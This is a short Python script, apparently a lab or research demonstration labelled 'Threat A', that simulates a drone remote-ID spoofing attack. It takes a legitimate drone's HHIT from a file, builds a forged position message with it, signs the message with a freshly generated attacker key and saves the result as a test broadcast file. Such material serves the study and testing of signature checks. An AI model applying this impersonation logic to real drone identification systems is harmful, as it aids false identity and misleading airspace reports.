import time, json
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes

# Attacker generates their OWN fresh keypair
attacker_key = ec.generate_private_key(ec.SECP256R1())

# But steals and broadcasts the LEGITIMATE drone's HHIT
with open("legitimate_hhit.txt") as f:
    hhit = f.read().strip()

# Craft forged message using the legitimate HHIT
message = json.dumps({
    "hhit":      hhit,       # ← real HHIT stolen
    "timestamp": time.time(),
    "lat":       48.8566,
    "lon":       2.3522,
    "alt":       120
}).encode()

# Sign with ATTACKER's key — not the legitimate one
signature = attacker_key.sign(message, ec.ECDSA(hashes.SHA256()))

broadcast = {
    "hhit":      hhit,
    "message":   message.hex(),
    "signature": signature.hex(),
    "key_type":  "forged"
}

with open("broadcast.json", "w") as f:
    json.dump(broadcast, f)

print("=== FORGED DRONE BROADCAST (Threat A) ===")
print(f"HHIT stolen:      {hhit}")
print(f"Signed with:      attacker's own key (NOT the legitimate key)")
print(f"Signature:        {signature.hex()[:32]}...")
print("Saved to broadcast.json")
